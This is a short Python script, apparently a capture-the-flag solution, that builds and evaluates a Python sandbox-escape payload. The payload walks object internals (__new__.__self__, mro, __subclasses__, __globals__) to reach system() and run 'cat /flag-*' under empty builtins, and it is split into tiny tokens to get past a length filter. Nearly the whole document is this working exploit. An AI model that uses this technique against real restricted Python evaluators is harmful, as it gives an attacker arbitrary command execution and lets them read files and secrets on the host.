# Abstract payload made only from <=2-char structural tokens, 3-char one-character strings, and four special identifiers.
F=[]
def z(*x):F.extend(x)
def S(s):
 for c in s:F.append(repr(c))
# (
z('(')
# (t:=().__new__.__self__),
z('(','t',':=','(',')','.', 'ID:new','.', 'ID:self',')',',')
# (o:=t.mro()[1]),
z('(','o',':=','t','.', 'ID:mro','(',')','[','1',']',')',',')
# (g:=o.__dict__["__getattribute__"]),
z('(','g',':=','o','.', 'ID:dict','[');S('__getattribute__');z(']',')',',')
# (c:=g(o,"__subclasses__")()[3*53]),
z('(','c',':=','g','(','o',',');S('__subclasses__');z(')', '(',')','[','3','*','53',']',')',',')
# (f:=g(c,"__init__")),
z('(','f',':=','g','(','c',',');S('__init__');z(')',')',',')
# g(f,"__globals__")["system"]("cat /flag-*")
z('g','(','f',',');S('__globals__');z(')','[');S('system');z(']','(');S('cat /flag-*');z(')')
# )
z(')')
# Render a readable equivalent with comment/newline after every token.
out=[]
for x in F:
 if x.startswith('ID:'):out.append({'ID:new':'__new__','ID:self':'__self__','ID:mro':'mro','ID:dict':'__dict__'}[x]+' #\n')
 else:out.append(x+' #\n')
src=''.join(out)
print('fragments',len(F),'short values',sorted({x for x in F if not x.startswith('ID:') and not (len(x)==3 and x[0] in "\"'")}))
print(src)
try:print('result',eval(src,{'__builtins__':{}}))
except Exception as e:
 import traceback;traceback.print_exc()
